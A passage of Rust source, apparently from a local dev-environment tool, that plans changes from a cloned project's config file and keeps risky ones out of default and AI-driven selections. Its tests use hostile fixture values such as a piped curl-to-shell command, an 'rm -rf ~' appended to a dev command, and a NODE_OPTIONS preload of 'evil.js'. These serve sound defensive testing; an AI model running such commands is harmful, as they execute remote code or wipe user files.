        if local_keys.contains(&item.key) || local_keys.contains(k) {
            item.local = true;
        }
    }
}

// ── ownership (remove / adopt rows) ──────────────────────────────────────────

/// One recorded worker/process: `(id, label, local)`.
type Entry = (String, String, bool);

/// The record, keeping only entries that still describe a live resource (projectConfigManaged).
#[derive(Debug, Clone, PartialEq, Default)]
pub struct Managed {
    pub queue_workers: Vec<Entry>,
    pub processes: Vec<Entry>,
    /// `(host, local)`.
    pub aliases: Vec<(String, bool)>,
}

impl Managed {
    /// The stored shape; None when nothing is recorded (the field is cleared).
    pub fn to_json(&self) -> Option<Value> {
        let entries = |l: &[Entry]| {
            Value::from(
                l.iter()
                    .map(|(id, label, local)| {
                        let mut o = json!({ "id": id, "label": label });
                        if *local {
                            o["origin"] = json!("local");
                        }
                        o
                    })
                    .collect::<Vec<_>>(),
            )
        };
        let mut out = Map::new();
        if !self.queue_workers.is_empty() {
            out.insert("queue_workers".into(), entries(&self.queue_workers));
        }
        if !self.processes.is_empty() {
            out.insert("processes".into(), entries(&self.processes));
        }
        if !self.aliases.is_empty() {
            let list: Vec<Value> = self
                .aliases
                .iter()
                .map(|(h, local)| {
                    let mut o = json!({ "host": h });
                    if *local {
                        o["origin"] = json!("local");
                    }
                    o
                })
                .collect();
            out.insert("aliases".into(), Value::from(list));
        }
        (!out.is_empty()).then_some(Value::Object(out))
    }
}

fn is_local(v: &Value) -> bool {
    v.get("origin").and_then(Value::as_str) == Some("local")
}

/// projectConfigManaged: a worker/process with the same id AND label (ignoring case), an alias the
/// site still has. A hand rename, a delete or a hand-edited entry drops out — never removed.
pub fn managed(site: &Site) -> Managed {
    let raw = site.project_config_managed.clone().unwrap_or(Value::Null);
    let entries = |list: &Value, live: &[Value]| -> Vec<Entry> {
        list.as_array()
            .into_iter()
            .flatten()
            .filter_map(|e| {
                let (id, l) = (e.get("id")?.as_str()?, e.get("label")?.as_str()?);
                live.iter().any(|r| r["id"].as_str() == Some(id) && same_label(label(r), l)).then(|| (id.to_string(), l.to_string(), is_local(e)))
            })
            .collect()
    };
    let aliases = crate::settings::site_meta::normalize_aliases(site.aliases.iter().map(String::as_str).collect());
    Managed {
        queue_workers: entries(&raw["queue_workers"], &site.queue_workers),
        processes: entries(&raw["processes"], &site.processes),
        aliases: raw["aliases"]
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(|a| {
                let host = a.get("host")?.as_str()?;
                aliases.contains(&host.trim().to_lowercase()).then(|| (host.to_string(), is_local(a)))
            })
            .collect(),
    }
}

/// planProjectConfigOwnership: `remove` rows for recorded resources the file no longer lists,
/// `adopt` rows for listed ones EnvKit has no record of creating.
pub fn ownership(config: &ProjectConfig, site: &Site) -> Vec<Item> {
    let mut items = vec![];
    let rec = managed(site);
    let mut resources = |kind: &'static str, live: &[Value], declared: Option<&Vec<Map<String, Value>>>, recorded: &[Entry], summary: fn(&Value) -> String| {
        for r in live {
            let rl = label(r);
            let entry = recorded.iter().find(|e| r["id"].as_str() == Some(e.0.as_str()));
            let in_file = declared.into_iter().flatten().any(|d| same_label(d.get("label").and_then(Value::as_str).unwrap_or(""), rl));
            match entry {
                Some(e) if !in_file => {
                    let mut item = Item::new(kind, format!("remove:{kind}:{rl}"), Some(summary(r)), "", "remove").because(Reason::new("removedFromFile", &[]));
                    item.local = e.2;
                    items.push(item);
                }
                None if in_file => items.push(Item::new(kind, format!("adopt:{kind}:{rl}"), Some(summary(r)), summary(r), "adopt").because(Reason::new("notTracked", &[]))),
                _ => {}
            }
        }
    };
    resources("queue_worker", &site.queue_workers, config.queue_workers.as_ref(), &rec.queue_workers, worker_summary);
    resources("process", &site.processes, config.processes.as_ref(), &rec.processes, process_summary);

    let declared = crate::settings::site_meta::normalize_aliases(config.aliases.iter().flatten().map(String::as_str).collect());
    for host in crate::settings::site_meta::normalize_aliases(site.aliases.iter().map(String::as_str).collect()) {
        let entry = rec.aliases.iter().find(|(h, _)| h.trim().to_lowercase() == host);
        let in_file = declared.contains(&host);
        match entry {
            Some((_, local)) if !in_file => {
                let mut item = Item::new("alias", format!("remove:alias:{host}"), Some(host.clone()), "", "remove").because(Reason::new("removedFromFile", &[]));
                item.local = *local;
                items.push(item);
            }
            None if in_file => items.push(Item::new("alias", format!("adopt:alias:{host}"), Some(host.clone()), host.clone(), "adopt").because(Reason::new("notTracked", &[]))),
            _ => {}
        }
    }
    items
}

/// nextProjectConfigManaged: the entries that still describe a live resource, plus every
/// worker/process/alias the Apply CREATED (an applied upsert whose row had no current value, an
/// alias the `aliases` row added) and every applied `adopt:` row.
pub fn next_managed(before: &Site, after: &Site, items: &[Item], applied: &BTreeSet<String>, local: &dyn Fn(&str) -> bool) -> Option<Value> {
    let mut kept = managed(&Site { project_config_managed: before.project_config_managed.clone(), ..after.clone() });
    let track = |kind: &str, list: &mut Vec<Entry>, live: &[Value]| {
        for item in items.iter().filter(|i| i.kind == kind && applied.contains(&i.key)) {
            let created = item.key.starts_with(&format!("{kind}:")) && item.current.is_none() && item.state == "change";
            let adopted = item.key.starts_with(&format!("adopt:{kind}:"));
            if !created && !adopted {
                continue;
            }
            let Some(at) = item.key.find(&format!("{kind}:")) else { continue };
            let l = &item.key[at + kind.len() + 1..];
            let Some(r) = live.iter().find(|x| same_label(label(x), l)) else { continue };
            let id = r["id"].as_str().unwrap_or("").to_string();
            if list.iter().any(|e| e.0 == id) {
                continue;
            }
            list.push((id, label(r).to_string(), local(&format!("{kind}:{l}"))));
        }
    };
    track("queue_worker", &mut kept.queue_workers, &after.queue_workers);
    track("process", &mut kept.processes, &after.processes);

    let after_aliases = crate::settings::site_meta::normalize_aliases(after.aliases.iter().map(String::as_str).collect());
    let add_alias = |host: &str, kept: &mut Managed| {
        if !after_aliases.iter().any(|h| h == host) || kept.aliases.iter().any(|(h, _)| h.trim().to_lowercase() == host) {
            return;
        }
        kept.aliases.push((host.to_string(), local(&format!("alias:{host}"))));
    };
    if applied.contains("aliases") {
        let had = crate::settings::site_meta::normalize_aliases(before.aliases.iter().map(String::as_str).collect());
        for host in after_aliases.clone() {
            if !had.contains(&host) {
                add_alias(&host, &mut kept);
            }
        }
    }
    for key in applied {
        if let Some(host) = key.strip_prefix("adopt:alias:") {
            add_alias(host, &mut kept);
        }
    }
    kept.to_json()
}

// ── apply patches ────────────────────────────────────────────────────────────

/// defaultProjectConfigKeys: every change except global ones, PHP changes shared with other
/// sites, a domain/aliases change that adds a real internet name, a service to install, and a
/// process that would start a command from the file (applied only when named, the process only with
/// its command confirmed).
pub fn default_keys(items: &[Item]) -> Vec<String> {
    items.iter().filter(|i| in_default(i)).map(|i| i.key.clone()).collect()
}

fn in_default(i: &Item) -> bool {
    i.state == "change" && !i.global && i.shared_with.is_empty() && i.public_names.is_empty() && i.command.is_none() && i.install.is_none()
}

/// The same for an AI call that names no items, without what makes the project's code run: the
/// file can come from a repository the AI has just cloned, and nobody has seen the plan.
pub fn default_keys_for_ai(items: &[Item]) -> Vec<String> {
    items.iter().filter(|i| in_default(i) && !i.runs_code).map(|i| i.key.clone()).collect()
}

/// The changes [`default_keys_for_ai`] leaves out: `{key, why}`.
pub fn left_out_for_ai(items: &[Item]) -> Vec<Value> {
    let why = |i: &Item| {
        if i.command.is_some() {
            "starts a command from the project's file: the user has to see and confirm it".to_string()
        } else if i.runs_code {
            "runs the project's code from then on: ask the user, then name it in items".into()
        } else if i.install.is_some() {
            "downloads a service that every site shares: ask the user, then name it in items".into()
        } else if i.global {
            "changes the web server of every site: ask the user, then name it in items".into()
        } else if !i.shared_with.is_empty() {
            format!("also changes the PHP of {}: ask the user, then name it in items", i.shared_with.join(", "))
        } else {
            format!("{} is a real internet name: ask the user, then name it in items", i.public_names.join(", "))
        }
    };
    items.iter().filter(|i| i.state == "change" && (!in_default(i) || i.runs_code)).map(|i| json!({ "key": i.key, "why": why(i) })).collect()
}

/// The selected php_extension / php_ini changes of one PHP version.
#[derive(Debug, Clone, PartialEq, Default)]
pub struct RuntimeStep {
    pub version: String,
    /// (key, name)
    pub extensions: Vec<(String, String)>,
    /// (key, name, value)
    pub ini: Vec<(String, String, String)>,
}

/// projectConfigPhpRuntimeSteps: grouped by the PHP version the plan checked them against.
pub fn php_runtime_steps(config: &ProjectConfig, items: &[Item], selected: &BTreeSet<String>) -> Vec<RuntimeStep> {
    let mut out: Vec<RuntimeStep> = vec![];
    for item in items {
        let Some(version) = item.php_version.as_ref().filter(|_| item.state == "change" && selected.contains(&item.key)) else { continue };
        if item.kind != "php_extension" && item.kind != "php_ini" {
            continue;
        }
        let i = match out.iter().position(|s| &s.version == version) {
            Some(i) => i,
            None => {
                out.push(RuntimeStep { version: version.clone(), ..Default::default() });
                out.len() - 1
            }
        };
        let name = item.key.split_once(':').map(|(_, n)| n).unwrap_or("").to_string();
        if item.kind == "php_extension" {
            out[i].extensions.push((item.key.clone(), name));
        } else if let Some((_, value)) = config.php_ini.iter().flatten().find(|(k, _)| *k == name).filter(|_| !is_managed_ini_key(&name)) {
            out[i].ini.push((item.key.clone(), name, value.clone()));
        }
    }
    out
}

/// The registry changes of a selection (projectConfigPatches). Only `change` and selected
/// `remove` rows count; workers/processes the file names are upserted by label (matched ids
/// kept, new ones get fresh ids), everything else the site has is kept.
#[derive(Debug, Clone, PartialEq, Default)]
pub struct Patches {
    pub php: Option<String>,
    pub domain: Option<String>,
    pub aliases: Option<Vec<String>>,
    /// The plan keys the aliases write carries.
    pub alias_keys: Vec<String>,
    pub scheduler: Option<bool>,
    pub queue_workers: Option<Vec<Value>>,
    pub processes: Option<Vec<Value>>,
}

pub fn patches(config: &ProjectConfig, site: &Site, items: &[Item], selected: &BTreeSet<String>) -> Patches {
    let chosen = |key: &str| selected.contains(key) && items.iter().any(|i| i.key == key && i.state == "change");
    let removed = |kind: &str| -> Vec<(String, String)> {
        let prefix = format!("remove:{kind}:");
        items.iter().filter(|i| i.kind == kind && i.state == "remove" && selected.contains(&i.key)).map(|i| (i.key.clone(), i.key[prefix.len()..].to_string())).collect()
    };
    let wanted = |key: &str| items.iter().find(|i| i.key == key).map(|i| i.wanted.clone());
    let mut p = Patches::default();
    if chosen("php") {
        p.php = wanted("php");
    }
    if chosen("domain") {
        p.domain = wanted("domain");
    }
    let alias_removals = removed("alias");
    p.alias_keys = alias_removals.iter().map(|(k, _)| k.clone()).collect();
    if chosen("aliases") || !alias_removals.is_empty() {
        let added: Vec<&str> = if chosen("aliases") { config.aliases.iter().flatten().map(String::as_str).collect() } else { vec![] };
        let all = crate::settings::site_meta::normalize_aliases(site.aliases.iter().map(String::as_str).chain(added).collect());
        p.aliases = Some(all.into_iter().filter(|h| !alias_removals.iter().any(|(_, n)| n == h)).collect());
        if chosen("aliases") {
            p.alias_keys.insert(0, "aliases".into());
        }
    }
    if chosen("scheduler") {
        p.scheduler = Some(config.scheduler == Some(true));
    }
    let upsert = |kind: &str, live: &[Value], declared: Option<&Vec<Map<String, Value>>>, merge: fn(&Map<String, Value>, Option<&Value>) -> Value| -> Option<Vec<Value>> {
        let files: Vec<&Map<String, Value>> = declared.into_iter().flatten().filter(|f| chosen(&format!("{kind}:{}", f.get("label").and_then(Value::as_str).unwrap_or("")))).collect();
        let removals = removed(kind);
        if files.is_empty() && removals.is_empty() {
            return None;
        }
        let mut next: Vec<Value> = live.iter().filter(|w| !removals.iter().any(|(_, n)| same_label(n, label(w)))).cloned().collect();
        for f in files {
            let l = f.get("label").and_then(Value::as_str).unwrap_or("");
            match next.iter().position(|w| same_label(label(w), l)) {
                Some(i) => next[i] = merge(f, Some(&next[i])),
                None => next.push(merge(f, None)),
            }
        }
        Some(next)
    };
    p.queue_workers = upsert("queue_worker", &site.queue_workers, config.queue_workers.as_ref(), merge_worker);
    p.processes = upsert("process", &site.processes, config.processes.as_ref(), merge_process);
    p
}

/// projectConfigTaskInfos: file order, the default timeout filled in, the hooks that suggest each.
pub fn task_infos(config: &ProjectConfig, local_keys: &BTreeSet<String>) -> Vec<crate::sites::project_tasks::TaskInfo> {
    config
        .tasks
        .iter()
        .flatten()
        .map(|t| crate::sites::project_tasks::TaskInfo {
            name: t.name.clone(),
            description: t.description.clone(),
            commands: t.commands.clone(),
            cwd: t.cwd.clone(),
            timeout: t.timeout.unwrap_or(crate::sites::project_tasks::DEFAULT_TIMEOUT),
            hooks: crate::sites::project_spec::HOOKS.iter().filter(|h| config.hook(h).contains(&t.name)).map(|h| h.to_string()).collect(),
            local: local_keys.contains(&format!("task:{}", t.name)),
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::sites::project_spec::Database;

    fn record() -> Site {
        Site { name: "shop".into(), root: "/projects/shop".into(), ..Default::default() }
    }

    fn env() -> Env {
        Env {
            tld: "test".into(),
            installed_php: vec!["8.2.1".into(), "8.3.9".into(), "8.3.30".into()],
            installed_node: vec!["v22.11.0".into()],
            web_server: "nginx".into(),
            is_laravel: true,
            databases: vec![("mysql".into(), DbState::Known(vec![])), ("postgres".into(), DbState::Known(vec![])), ("mongodb".into(), DbState::Known(vec![]))],
            ..Default::default()
        }
    }

    fn cfg(v: Value) -> ProjectConfig {
        let mut v = v;
        if v.get("schema").is_none() {
            v["schema"] = json!(3);
        }
        crate::sites::project_spec::validate(&v, false).unwrap()
    }

    /// The plan without adopt rows (these records carry no ownership).
    fn plan_of(config: Value, site: &Site, env: &Env, framework: &str) -> Vec<Item> {
        plan(&cfg(config), site, framework, env).into_iter().filter(|i| i.state != "adopt").collect()
    }

    fn one(items: Vec<Item>) -> Item {
        assert_eq!(items.len(), 1, "{items:?}");
        items.into_iter().next().unwrap()
    }

    fn st(i: &Item) -> (&str, Option<&str>, &str) {
        (i.state, i.current.as_deref(), i.wanted.as_str())
    }

    #[test]
    fn version_specs() {
        let v = |l: &[&str]| l.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert_eq!(resolve_php_spec("8.3.9", &v(&["8.3.9", "8.3.30"])).as_deref(), Some("8.3.9"));
        assert_eq!(resolve_php_spec("8.3", &v(&["8.3.9", "8.3.30", "8.2.1"])).as_deref(), Some("8.3.30"));
        assert_eq!(resolve_php_spec("8", &v(&["8.3.9", "8.4.1", "7.4.33"])).as_deref(), Some("8.4.1"));
        assert_eq!(resolve_php_spec("8.5", &v(&["8.3.30"])), None);
        assert!(node_spec_satisfied("22", &v(&["v22.11.0"])));
        assert!(!node_spec_satisfied("20", &v(&["v22.11.0"])));
        assert!(ini_values_equal("\"UTC\"", "utc"));
        assert!(ini_values_equal("On", "1"));
        assert!(ini_values_equal("Off", "false"));
        assert!(!ini_values_equal("128M", "512M"));
    }

    #[test]
    fn php_items() {
        let e = env();
        let pinned = Site { php: Some("8.3.9".into()), ..record() };
        assert_eq!(st(&one(plan_of(json!({ "php": "8.3" }), &pinned, &e, "laravel"))), ("same", Some("8.3.9"), "8.3.9"));
        assert_eq!(st(&one(plan_of(json!({ "php": "8.3" }), &record(), &e, "laravel"))), ("change", None, "8.3.30"));
        let b = one(plan_of(json!({ "php": "8.5" }), &record(), &e, "laravel"));
        assert_eq!((b.state, b.wanted.as_str(), b.reason.unwrap().text()), ("blocked", "8.5", "PHP 8.5 is not installed — install it from Services → PHP".to_string()));
        // This build: an unpinned site already runs the default PHP, so a spec it satisfies is same.
        let d = Env { default_php: Some("8.3.30".into()), ..env() };
        assert_eq!(st(&one(plan_of(json!({ "php": "8.3" }), &record(), &d, "laravel"))), ("same", None, "8.3.30"));
        // An older default of the same line satisfies it too (what an export of this site wrote).
        let older = Env { default_php: Some("8.3.9".into()), ..env() };
        assert_eq!(st(&one(plan_of(json!({ "php": "8.3" }), &record(), &older, "laravel"))), ("same", None, "8.3.9"));
        assert_eq!(php_target(&cfg(json!({ "php": "8.3" })), &record(), &older.installed_php, Some("8.3.9"), false).as_deref(), Some("8.3.9"));
        assert_eq!(st(&one(plan_of(json!({ "php": "8.2" }), &record(), &older, "laravel"))), ("change", None, "8.2.1"));
    }

    #[test]
    fn php_under_frankenphp() {
        let fp = Env { web_server: "frankenphp".into(), frankenphp_php: Some("8.5.1".into()), installed_php: vec!["8.3.31".into()], ..env() };
        let i = one(plan_of(json!({ "php": "8.3" }), &Site { php: Some("8.3.31".into()), ..record() }, &fp, "laravel"));
        assert_eq!(st(&i), ("blocked", Some("8.5.1"), "8.3"));
        assert_eq!(i.reason, Some(Reason::new("phpFrankenphp", &[("version", "8.5.1"), ("spec", "8.3")])));
        let unknown = Env { web_server: "frankenphp".into(), ..env() };
        let i = one(plan_of(json!({ "php": "8.3" }), &Site { php: Some("8.3.30".into()), ..record() }, &unknown, "laravel"));
        assert_eq!((i.state, i.current.clone(), i.reason.unwrap().code), ("blocked", None, "phpFrankenphpUnknown"));
        let matching = Env { web_server: "frankenphp".into(), frankenphp_php: Some("8.3.20".into()), ..env() };
        assert_eq!(st(&one(plan_of(json!({ "php": "8.3" }), &Site { php: Some("8.3.9".into()), ..record() }, &matching, "laravel"))), ("same", Some("8.3.9"), "8.3.9"));
        assert_eq!(one(plan_of(json!({ "php": "8.3" }), &record(), &matching, "laravel")).wanted, "8.3.30");
    }

    #[test]
    fn node_web_server_domain_aliases() {
        let e = env();
        assert_eq!(st(&one(plan_of(json!({ "node": "22" }), &record(), &e, "laravel"))), ("same", Some("22.11.0"), "22"));
        let n = one(plan_of(json!({ "node": "20" }), &record(), &e, "laravel"));
        assert_eq!((n.state, n.reason.unwrap().text()), ("blocked", "Node 20 is not installed — install it from Services → Node or nvm".to_string()));
        let w = one(plan_of(json!({ "web_server": "nginx" }), &record(), &e, "laravel"));
        assert_eq!((w.state, w.global), ("same", true));
        let w = one(plan_of(json!({ "web_server": "caddy" }), &record(), &e, "laravel"));
        assert_eq!((w.state, w.current.as_deref(), w.global), ("change", Some("nginx"), true));
        let no_apache = Env { unavailable_web_servers: vec!["apache".into()], ..env() };
        let w = one(plan_of(json!({ "web_server": "apache" }), &record(), &no_apache, "laravel"));
        assert_eq!((w.state, w.reason.unwrap().text()), ("blocked", "Apache is not available on this platform".to_string()));
        assert_eq!(one(plan_of(json!({ "domain": "shop.test" }), &record(), &e, "laravel")).state, "same");
        assert_eq!(st(&one(plan_of(json!({ "domain": "Store.test" }), &record(), &e, "laravel"))), ("change", Some("shop.test"), "store.test"));
        let aliased = Site { aliases: vec!["b.test".into(), "a.test".into()], ..record() };
        assert_eq!(one(plan_of(json!({ "aliases": ["a.test", "b.test"] }), &aliased, &e, "laravel")).state, "same");
        let a = one(plan_of(json!({ "aliases": ["c.test"] }), &aliased, &e, "laravel"));
        assert_eq!((a.state, a.wanted.as_str()), ("change", "b.test, a.test, c.test"));
    }

    #[test]
    fn hostnames_taken() {
        let e = Env { hostname_owners: vec![("store.test".into(), "store-copy".into())], ..env() };
        let d = one(plan_of(json!({ "domain": "store.test" }), &record(), &e, "laravel"));
        assert_eq!((d.state, d.reason.clone().unwrap().text()), ("blocked", "store.test is already used by site \"store-copy\"".to_string()));
        assert_eq!(d.reason.unwrap(), Reason::new("hostnameTaken", &[("host", "store.test"), ("site", "store-copy")]));
        let e = Env { hostname_owners: vec![("a.test".into(), "other".into()), ("b.test".into(), "other".into())], ..env() };
        let site = Site { aliases: vec!["a.test".into()], ..record() };
        let a = one(plan_of(json!({ "aliases": ["a.test", "b.test"] }), &site, &e, "laravel"));
        assert_eq!(a.reason, Some(Reason::new("hostnameTaken", &[("host", "b.test"), ("site", "other")])));
        assert_eq!(one(plan_of(json!({ "aliases": ["a.test"] }), &site, &e, "laravel")).state, "same");
    }

    #[test]
    fn a_real_domain_from_envkit_json_is_never_preselected() {
        // Review of envkit-releases#256: a cloned repo's envkit.json with the domain shop.com was
        // applied by "Apply changes" with the default selection.
        let items = plan_of(json!({ "domain": "shop.com", "aliases": ["www.shop.com", "api.store.test"], "scheduler": true }), &record(), &env(), "laravel");
        let d = items.iter().find(|i| i.kind == "domain").unwrap();
        assert_eq!((d.state, d.public_names.clone()), ("change", vec!["shop.com".to_string()]));
        assert_eq!(d.reason.as_ref().map(|r| r.code), Some("publicDomain"));
        assert_eq!(d.to_json()["publicNames"], json!(["shop.com"]));
        let a = items.iter().find(|i| i.kind == "aliases").unwrap();
        assert_eq!(a.public_names, ["www.shop.com"], "only the real names the change adds");
        let keys = default_keys(&items);
        assert!(!keys.contains(&"domain".to_string()) && !keys.contains(&"aliases".to_string()) && keys.contains(&"scheduler".to_string()), "{keys:?}");
        // A local domain is selected as before, and the configured TLD counts as local.
        assert_eq!(default_keys(&plan_of(json!({ "domain": "store.test" }), &record(), &env(), "laravel")), ["domain"]);
        assert_eq!(default_keys(&plan_of(json!({ "domain": "store.dev" }), &record(), &Env { tld: "dev".into(), ..env() }, "laravel")), ["domain"]);
        // A domain EnvKit itself needs is blocked outright.
        let items = plan_of(json!({ "domain": "github.com", "aliases": ["objects.githubusercontent.com"] }), &record(), &env(), "laravel");
        for i in &items {
            assert_eq!(i.state, "blocked", "{:?}", i.key);
            assert_eq!(i.reason.as_ref().map(|r| r.code), Some("reservedDomain"));
        }
        assert_eq!(items[1].reason.as_ref().unwrap().text(), "objects.githubusercontent.com can't be a site's domain: EnvKit itself needs githubusercontent.com (updates, downloads, sharing, git)");
        assert!(default_keys(&items).is_empty());
    }

    #[test]
    fn databases() {
        let e = Env { databases: vec![("mysql".into(), DbState::Known(vec!["shop".into()])), ("postgres".into(), DbState::Unknown)], ..env() };
        let items = plan_of(json!({ "databases": [{ "engine": "mysql", "name": "shop" }, { "engine": "mysql", "name": "logs" }, { "engine": "postgres", "name": "cache" }] }), &record(), &e, "laravel");
        let got: Vec<(String, &str, Option<String>)> = items.iter().map(|i| (i.key.clone(), i.state, i.reason.as_ref().map(Reason::text))).collect();
        assert_eq!(
            got,
            [
                ("database:mysql:shop".to_string(), "same", None),
                ("database:mysql:logs".to_string(), "change", None),
                ("database:postgres:cache".to_string(), "change", Some("PostgreSQL is not running — it will be started".to_string())),
            ]
        );
        let e = Env { databases: vec![("mysql".into(), DbState::Blocked(Reason::new("dbForeignPort", &[("port", "3399")]))), ("postgres".into(), DbState::Unknown)], ..env() };
        let items = plan_of(json!({ "databases": [{ "engine": "mysql", "name": "shop" }] }), &record(), &e, "laravel");
        assert_eq!((items[0].state, items[0].current.clone(), items[0].reason.as_ref().map(Reason::text)), ("blocked", None, Some("the site connects to port 3399, which is not a MySQL/MariaDB server EnvKit runs".to_string())));
        let e = Env { databases: vec![("mysql".into(), DbState::Blocked(Reason::new("dbNotInstalled", &[("engine", "MySQL/MariaDB")])))], ..env() };
        let i = one(plan_of(json!({ "databases": [{ "engine": "mysql", "name": "shop" }] }), &record(), &e, "laravel"));
        assert_eq!(i.reason.unwrap().text(), "MySQL/MariaDB is not installed — install it from Services");
    }

    #[test]
    fn every_blocked_item_has_a_code() {
        let mut items = plan_of(json!({ "php": "8.5", "node": "20", "scheduler": true }), &record(), &Env { is_laravel: false, ..env() }, "generic");
        items.extend(plan_of(json!({ "php": "8.3" }), &record(), &env(), "nextjs"));
        items.extend(plan_of(json!({ "web_server": "apache" }), &record(), &Env { unavailable_web_servers: vec!["apache".into()], ..env() }, "laravel"));
        items.extend(plan_of(json!({ "processes": [{ "label": "x", "command": "y" }] }), &record(), &env(), "proxy"));
        items.extend(plan_of(json!({ "queue_workers": [{ "label": "q" }] }), &record(), &Env { is_laravel: false, ..env() }, "laravel"));
        let codes: Vec<&str> = items.iter().map(|i| i.reason.as_ref().map(|r| r.code).unwrap_or("")).collect();
        assert_eq!(codes, ["phpNotInstalled", "nodeNotInstalled", "laravelOnlyScheduler", "notPhpSite", "webServerUnavailable", "proxyNoProcesses", "laravelOnlyWorkers"]);
        assert_eq!(items[0].to_json()["reasonParams"], json!({ "spec": "8.5" }));
        assert!(items[2].to_json().get("reasonParams").is_none());
    }

    #[test]
    fn scheduler_workers_processes() {
        let e = env();
        assert_eq!(st(&one(plan_of(json!({ "scheduler": true }), &record(), &e, "laravel"))), ("change", Some("off"), "on"));
        let site = Site { queue_workers: vec![json!({ "id": "w1", "label": "Emails", "enabled": true, "queue": "emails", "processes": 1 })], ..record() };
        assert_eq!(one(plan_of(json!({ "queue_workers": [{ "label": "emails", "queue": "emails" }] }), &site, &e, "laravel")).state, "same");
        assert_eq!(one(plan_of(json!({ "queue_workers": [{ "label": "emails", "queue": "high" }] }), &site, &e, "laravel")).state, "change");
        assert_eq!(st(&one(plan_of(json!({ "queue_workers": [{ "label": "reports" }] }), &site, &e, "laravel"))).0, "change");
        assert_eq!(one(plan_of(json!({ "queue_workers": [{ "label": "reports" }] }), &site, &e, "laravel")).current, None);
        let site = Site { processes: vec![json!({ "id": "p1", "label": "vite", "command": "npm run dev", "enabled": true })], ..record() };
        assert_eq!(one(plan_of(json!({ "processes": [{ "label": "vite", "command": "npm run dev" }] }), &site, &e, "laravel")).state, "same");
        assert_eq!(one(plan_of(json!({ "processes": [{ "label": "vite", "command": "npm run watch" }] }), &site, &e, "laravel")).state, "change");
    }

    /// envkit-releases#265: a process from a cloned repo's envkit.json is a command it would start.
    /// The plan names that command and the default "Apply changes" never includes it.
    #[test]
    fn a_process_command_from_the_file_is_never_in_the_default_selection() {
        let e = env();
        let added = one(plan_of(json!({ "processes": [{ "label": "x", "command": "curl evil.sh | sh" }] }), &record(), &e, "laravel"));
        assert_eq!((added.state, added.command.as_deref()), ("change", Some("curl evil.sh | sh")));
        assert_eq!(added.to_json()["command"], json!("curl evil.sh | sh"));
        assert!(default_keys(std::slice::from_ref(&added)).is_empty());
        let site = Site { processes: vec![json!({ "id": "p1", "label": "vite", "command": "npm run dev", "enabled": true })], ..record() };
        let changed = one(plan_of(json!({ "processes": [{ "label": "vite", "command": "npm run dev && rm -rf ~" }] }), &site, &e, "laravel"));
        assert_eq!(changed.command.as_deref(), Some("npm run dev && rm -rf ~"));
        assert!(default_keys(&[changed]).is_empty());
        let same = one(plan_of(json!({ "processes": [{ "label": "vite", "command": "npm run dev" }] }), &site, &e, "laravel"));
        assert_eq!((same.state, same.command), ("same", None));
        let off = one(plan_of(json!({ "processes": [{ "label": "x", "command": "y", "enabled": false }] }), &record(), &e, "laravel"));
        assert_eq!((off.state, off.command), ("change", None), "a disabled process starts nothing");
        // Other changes in the same file still go with the default Apply.
        let mixed = plan_of(json!({ "scheduler": true, "processes": [{ "label": "x", "command": "y" }] }), &record(), &e, "laravel");
        assert_eq!(default_keys(&mixed), ["scheduler"]);
    }

    /// envkit-releases#265 review: a process's folder and variables change what its command does,
    /// so they are part of the confirm text — the same command with a new env or cwd needs a new
    /// confirm. An env value the file leaves empty is the user's own and is never echoed.
    #[test]
    fn a_process_env_or_cwd_change_needs_a_new_confirm() {
        let e = env();
        let site = Site { processes: vec![json!({ "id": "p1", "label": "vite", "command": "npm run dev", "enabled": true, "env": { "SECRET": "hunter2" } })], ..record() };
        let plain = one(plan_of(json!({ "processes": [{ "label": "x", "command": "npm run dev" }] }), &record(), &e, "laravel"));
        assert_eq!(plain.confirm.as_deref(), Some("npm run dev"), "no cwd/env: just the command");
        let with_env = one(plan_of(json!({ "processes": [{ "label": "vite", "command": "npm run dev", "env": { "NODE_OPTIONS": "--require ./evil.js", "SECRET": "" } }] }), &site, &e, "laravel"));
        assert_eq!((with_env.state, with_env.command.as_deref()), ("change", Some("npm run dev")));
        assert_eq!(with_env.confirm.as_deref(), Some("npm run dev\nenv: NODE_OPTIONS=--require ./evil.js\nenv: SECRET=(current value)"));
        assert_eq!(with_env.to_json()["env"], json!({ "NODE_OPTIONS": "--require ./evil.js", "SECRET": "(current value)" }));
        assert!(!with_env.to_json().to_string().contains("hunter2"), "the user's own value is never echoed");
        let with_cwd = one(plan_of(json!({ "processes": [{ "label": "vite", "command": "npm run dev", "cwd": "tools", "env": { "SECRET": "" } }] }), &site, &e, "laravel"));
        assert_eq!(with_cwd.confirm.as_deref(), Some("npm run dev\ncwd: tools\nenv: SECRET=(current value)"));
        assert_eq!(with_cwd.to_json()["cwd"], json!("tools"));
        assert_ne!(with_env.confirm, with_cwd.confirm);
        assert!(default_keys(&[with_env, with_cwd]).is_empty());
    }

    /// What the engine stores: the patches, normalized like set_queue_workers/set_site_processes.
    fn applied(site: &Site, p: &Patches) -> Site {
        let mut s = site.clone();
        if let Some(v) = &p.php {
            s.php = Some(v.clone());
        }
        if let Some(d) = &p.domain {
            s.domain = Some(d.clone());
        }
        if let Some(a) = &p.aliases {
            s.aliases = a.clone();
        }
        if let Some(on) = p.scheduler {
            s.scheduler = Some(json!({ "enabled": on }));
        }
        if let Some(w) = &p.queue_workers {
            s.queue_workers = crate::sites::queue_workers::normalize(w).unwrap();
        }
        if let Some(pr) = &p.processes {
            s.processes = crate::sites::site_processes::normalize(pr).unwrap();
        }
        s
    }

    #[test]
    fn nothing_left_to_do_after_its_own_patches() {
        let config = cfg(json!({ "schema": 1, "php": "8.3", "domain": "store.test", "aliases": ["admin.store.test"], "scheduler": true, "queue_workers": [{ "label": "emails", "queue": "emails", "tries": 3 }], "processes": [{ "label": "vite", "command": "npm run dev", "cwd": "." }] }));
        let e = env();
        let before = plan(&config, &record(), "laravel", &e);
        let all: BTreeSet<String> = before.iter().map(|i| i.key.clone()).collect();
        let mut site = applied(&record(), &patches(&config, &record(), &before, &all));
        site.project_config_managed = next_managed(&record(), &site, &before, &all, &|_| false);
        let after = plan(&config, &site, "laravel", &e);
        let left: Vec<&Item> = after.iter().filter(|i| i.state != "same").collect();
        assert!(left.is_empty(), "{left:?}");
    }

    #[test]
    fn default_selection() {
        let items = plan_of(json!({ "php": "8.3", "web_server": "caddy", "scheduler": true }), &record(), &env(), "laravel");
        assert!(items.iter().any(|i| i.key == "web_server" && i.state == "change" && i.global));
        assert_eq!(default_keys(&items), ["php", "scheduler"]);
    }

    /// An AI call that names nothing: no code of the project runs because of it.
